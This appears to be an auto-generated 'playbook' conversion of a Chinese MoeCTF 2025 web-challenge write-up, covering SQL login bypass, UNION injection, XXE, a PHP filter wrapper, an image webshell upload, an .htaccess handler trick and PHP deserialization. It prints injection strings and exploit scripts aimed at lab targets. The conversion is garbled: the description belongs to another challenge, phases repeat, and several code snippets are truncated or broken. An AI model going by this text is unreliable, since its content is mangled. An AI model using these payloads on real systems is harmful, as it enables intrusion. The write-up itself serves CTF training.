# Nick 的 MoeCTF 2025 Writeups（除挑战题）

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-00B7F85A242AEECC`
> Repository: XDSEC/MoeCTF_2025
> Original path: writeups/Nick/moectf2025wp.md
> Source: https://github.com/XDSEC/MoeCTF_2025/blob/da9e708029f4666da270064c5776ddd29c61dd6f/writeups/Nick/moectf2025wp.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** MoeCTF 2025
**Difficulty:** 

## Description

JavaScript 层面禁止粘贴，F12 找到输入框，取消 paste 事件的绑定，粘贴附件内容即可 也可以在 JS 文件中直接找到 Flag

## Concept

JavaScript 层面禁止粘贴，F12 找到输入框，取消 paste 事件的绑定，粘贴附件内容即可 也可以在 JS 文件中直接找到 Flag

## Objective

Reproduce the documented solution for Nick 的 MoeCTF 2025 Writeups（除挑战题） and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- [SQL 闭合绕过] 06 第六章 藏经禁制？玄机初探！
- [SQL 联合注入] 08 第八章 天衍真言，星图显圣
- [SQL 联合注入] 08 第八章 天衍真言，星图显圣 (command 2)
- [XXE] 10 第十章 天机符阵

## Tools

burpsuite, netcat, python, file, dig

## Phases

### analysis: [SQL 闭合绕过] 06 第六章 藏经禁制？玄机初探！

省流：一个登录页面。（不告诉我账号密码就让我登录，~~难道我是神仙吗哈哈？~~） "九重玄机锁..."K皇沉吟，"此乃'天衍真言术'的入门考验！所谓玄机禁制，实则是以特殊'真言'构筑的规则牢笼——在凡俗界，称之为'数据库'；其破解之道，名为'注入之术'！” 阅读小说，提示可能要注入。登录页面首先考虑 SQL 注入。 先假设服务器后端编写了这样的不安全的 PHP 代码来完成登录 由于后端选择直接拼接我们的输入和 sql命令，所以我们可以通过构造闭合来绕过这条检验。 最终构造：username=-1' or '1'='1'# 1' 使前面的单引号闭合，or '1'='1' 使 条件永远成立，#注释掉后面的全部指令，最终结果就是后端错误地返回了全部用户，我们成功绕过登录。

```php
$sql = "SELECT * FROM users WHERE username='$username' AND password=<REDACTED_SECRET>'";
$result = $conn->query($sql);
if ($result->num_rows > 0) {
    // 登录成功
} else {
    // 不成功
}
```

### analysis: [SQL 联合注入] 08 第八章 天衍真言，星图显圣

先尝试和第六章一样的 payload, 这次的输出是 Welcome admin。 有输出说明注入类型不变，后端还是形如 $sql = "SELECT * FROM users WHERE username='$username' AND password=<REDACTED_SECRET>'"; 的构造。 如果这里回显的逻辑是 Welcome ${result} 的话，我们可以推测 user 表只有 admin 一行用户（虽然没啥用）。这里没有直接给出 Flag，我们就要通过注入去数据库拿了。 此术为破解玄机阁禁制的无上秘法，需精通"SELECT、UNION、FROM"三大真言精髓。相传此术修至大成，可洞悉万物本源，破解一切禁制。然修习此术需极高悟性，千年来唯xt长老等寥寥数人掌握。 根据提示，我们这次要用到"SELECT、UNION、FROM"。先尝试套公式拿到存储用户的表的列数，和所有表的名称 经过尝试，我们得到这个数据库存在 flag, users 两张表，且 users 表具有两列数据。我们要找的 Flag 应该就在 flag 表里面。于是，大胆猜测 flag 表只有一列，写出最终注入：

Documented artifact:
# 先试这个，假设只有一列
-1' union select group_concat(table_name) from information_schema.tables where table_schema=database()#
# 两列
-1' union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()#
# 有回显了，但是顺序反了
-1' union select group_concat(table_name),1 from information_schema.tables where table_schema=database()#

### analysis: [SQL 联合注入] 08 第八章 天衍真言，星图显圣 (command 2)

先尝试和第六章一样的 payload, 这次的输出是 Welcome admin。 有输出说明注入类型不变，后端还是形如 $sql = "SELECT * FROM users WHERE username='$username' AND password=<REDACTED_SECRET>'"; 的构造。 如果这里回显的逻辑是 Welcome ${result} 的话，我们可以推测 user 表只有 admin 一行用户（虽然没啥用）。这里没有直接给出 Flag，我们就要通过注入去数据库拿了。 此术为破解玄机阁禁制的无上秘法，需精通"SELECT、UNION、FROM"三大真言精髓。相传此术修至大成，可洞悉万物本源，破解一切禁制。然修习此术需极高悟性，千年来唯xt长老等寥寥数人掌握。 根据提示，我们这次要用到"SELECT、UNION、FROM"。先尝试套公式拿到存储用户的表的列数，和所有表的名称 经过尝试，我们得到这个数据库存在 flag, users 两张表，且 users 表具有两列数据。我们要找的 Flag 应该就在 flag 表里面。于是，大胆猜测 flag 表只有一列，写出最终注入：

Documented artifact:
-1' union select *,1 from flag;#

### analysis: [XXE] 10 第十章 天机符阵

省流：flag在flag.txt里 提示看不出来什么，访问页面，随意输入尝试提交。 根据输出内容，猜测本题考察XML注入（关于XML注入，参考：www.cnblogs.com/backlion/p/9302528.html）在DTD里构造外部引用实体可得 Flag

Documented artifact:

]>
&file;

### analysis: [XXE] 10 第十章 天机符阵_revenge

先试一试非 revenge 版我们的 payload，直接拿到答案。

Documented artifact:

]>
&file;

### analysis: [PHP 伪协议] 11 第十一章 千机变·破妄之眼

省流：HDdss 看到了 GET 参数名由m,n,o,p,q这五个字母组成（每个字母出现且仅出现一次），长度正好为 5，虽然不清楚字母的具体顺序，但是他知道参数名等于参数值才能进入。 阵中符箓瞬息万变，参数真名每时不同。 想要爆破时刻变化的 1/5! 的参数概率有点低，我们考虑转变方向，想象出题人会怎样写这段检验代码，我们写出以下伪代码： 如果后端这样编写检验逻辑，那么不难想到，我们完全可以通过传入所有可能排列的方式来绕过这里。 编写脚本生成 get 参数，发现我们被重定向到了/find.php。我们浏览器访问，发现一个文件系统，查看 flag.php： 出题人说 flag 就在这儿，我们经过一番搜寻确实没发现其他地方藏有 Flag，暂且相信他。我们只能推测 flag 被注释掉导致无法被渲染，这里尝试伪协议 base64 编码一下： php://filter/read=convert.base64-encode/resource=flag.php 拿到 Flag

Documented artifact:
var real_para = get_random_mnopq();
setInterval(()=>{
  //每隔1s刷新一次
  real_para = get_random_mnopq(); //获得随机排列
}, 1000);

// core logic
if($_GET[real_para] && $_GET[real_para]==real_para){
  pass;
}
else{
  error;
}

### analysis: [PHP 伪协议] 11 第十一章 千机变·破妄之眼 (command 2)

省流：HDdss 看到了 GET 参数名由m,n,o,p,q这五个字母组成（每个字母出现且仅出现一次），长度正好为 5，虽然不清楚字母的具体顺序，但是他知道参数名等于参数值才能进入。 阵中符箓瞬息万变，参数真名每时不同。 想要爆破时刻变化的 1/5! 的参数概率有点低，我们考虑转变方向，想象出题人会怎样写这段检验代码，我们写出以下伪代码： 如果后端这样编写检验逻辑，那么不难想到，我们完全可以通过传入所有可能排列的方式来绕过这里。 编写脚本生成 get 参数，发现我们被重定向到了/find.php。我们浏览器访问，发现一个文件系统，查看 flag.php： 出题人说 flag 就在这儿，我们经过一番搜寻确实没发现其他地方藏有 Flag，暂且相信他。我们只能推测 flag 被注释掉导致无法被渲染，这里尝试伪协议 base64 编码一下： php://filter/read=convert.base64-encode/resource=flag.php 拿到 Flag

```python
from itertools import permutations
import requests
payload = {}
for p in permutations("mnopq"):
    payload["".join(p)] = "".join(p)

res = requests.get("http://127.0.0.1:38067", params=payload)
print(res.url, res.text)
```

### analysis: [图片马] 13 第十三章 通幽关·灵纹诡影

本题考图片马 https://blog.csdn.net/weixin_42789937/article/details/128268458 由于未对拓展名做出要求，我们生成 .php 后缀的符合要求的图片，附加上一句话木马即可 FF D8 FF 是 JPEG 文件格式的“魔术数字”或文件签名的一部分,不用刻意去管。 成功上传后使用蚁剑 getshell 即可得到 Flag。

```python
# Create a tiny valid JPEG and embed a PHP webshell both as a JPEG comment and appended to the end.

from PIL import Image
from pathlib import Path
out_path = Path("shell.php")

# 1) Make a tiny JPEG
img = Image.new("RGB", (16, 16), (123, 200, 50))
php_payload = b''

img.save(out_path, format="JPEG", quality=80)

# 2) Append the same payload to the end of the file (survives most image operations)
with open(out_path, "ab") as f:
    f.write(b"\n")
    f.write(php_payload)
    f.write(b"\n")
```

### analysis: [.htaccess 文件上传] 14 第十四章 御神关·补天玉碑

省流：Apache有一个特殊文件，是什么呢？ 九块残破玉碑悬浮在魔气风暴中，碑文被腐蚀得支离破碎。唯首碑勉强可辨： 御神关任务： 【补天】修复守护玉碑 【斩魔】激活玉碑镇压魔心 这次得多读一点小说才能获取完整的提示，先访问题目，这次题目做了“禁止上传攻伐符咒（如.php, .php5, .jsp, .asp等邪道术法）”的限制，这就意味着如果我们上传 jpg 等格式的图片马就会被简单地被服务器识别成图片，不会执行其中的 php 代码。 于是我们上网搜索提示信息。 我们能够操作的只有 /uploads 这一特定目录，无法访问 httpd.conf 配置，故进一步了解 .htaccess 文件: http://developer.mozilla.org/en-US/docs/Learn_web_development/Extensions/Server-side/Apache_Configuration_htaccess 我们的思路就是通过 .htaccess 重写服务器识别我们上传的图片马的逻辑，使我们对其的请求被识别为 PHP 页面。 先上传这个 .htaccess 文件，再上传 .j

Documented artifact:

  RewriteEngine On
  Rew... # 残缺
  ...魔气侵蚀... # 魔化文字
</IfMod... # 残缺

### analysis: [.htaccess 文件上传] 14 第十四章 御神关·补天玉碑 (command 2)

省流：Apache有一个特殊文件，是什么呢？ 九块残破玉碑悬浮在魔气风暴中，碑文被腐蚀得支离破碎。唯首碑勉强可辨： 御神关任务： 【补天】修复守护玉碑 【斩魔】激活玉碑镇压魔心 这次得多读一点小说才能获取完整的提示，先访问题目，这次题目做了“禁止上传攻伐符咒（如.php, .php5, .jsp, .asp等邪道术法）”的限制，这就意味着如果我们上传 jpg 等格式的图片马就会被简单地被服务器识别成图片，不会执行其中的 php 代码。 于是我们上网搜索提示信息。 我们能够操作的只有 /uploads 这一特定目录，无法访问 httpd.conf 配置，故进一步了解 .htaccess 文件: http://developer.mozilla.org/en-US/docs/Learn_web_development/Extensions/Server-side/Apache_Configuration_htaccess 我们的思路就是通过 .htaccess 重写服务器识别我们上传的图片马的逻辑，使我们对其的请求被识别为 PHP 页面。 先上传这个 .htaccess 文件，再上传 .j

Documented artifact:

    SetHandler application/x-httpd-php

### analysis: [PHP 反序列化] 17 第十七章 星骸迷阵·神念重构

简单的反序列化，注意 urlencode。关于 PHP 反序列化，请学习：https://hello-ctf.com/hc-web/php_unser_base/ PoC:

```php
a);
    }
}

$pwn = new A();
$pwn->a = "system('ls /');";
echo urlencode(serialize($pwn));
```

### analysis: [PHP 反序列化] 18 第十八章 万卷诡阁·功法连环

先了解一下怎么构造含有 private 属性的类的反序列化 payload。 方法 A — Reflection（推荐） 要点：创建对象（可跳过构造），用 ReflectionProperty::setAccessible(true) 写入私有属性，然后 serialize()。 要点提示： 用 newInstanceWithoutConstructor() 跳过构造器（若需可直接 new）。 setAccessible(true) 使 private 可写。 方法 B — 手工构造序列化字符串（直接输出 payload） 要点：私有属性键名格式为 "\0ClassName\0prop"（含 null byte），序列化格式需准确的字节长度（strlen）。 要点提示： 私有属性键名必须包含 \0ClassName\0prop（字节计数）。 strlen() 用于字节长度计算（非常重要）。 然后我们审题，给了我们两个类PersonA和PersonB。注意到可利用的eval在PersonB但是我们无法直接调用work方法，而PersonA的_wakeup魔法方法提供了调用任何方法的机会，

```php
newInstanceWithoutConstructor();

$prop = $rc->getProperty('name');
$prop->setAccessible(true);

$b = new PersonB(); $b->name = 'payload';
$prop->setValue($obj, $b);

echo serialize($obj), PHP_EOL;
```

## Source

- Repository: `XDSEC/MoeCTF_2025`
- Path: `writeups/Nick/moectf2025wp.md`
- Commit: `da9e708029f4666da270064c5776ddd29c61dd6f`
- URL: https://github.com/XDSEC/MoeCTF_2025/blob/da9e708029f4666da270064c5776ddd29c61dd6f/writeups/Nick/moectf2025wp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
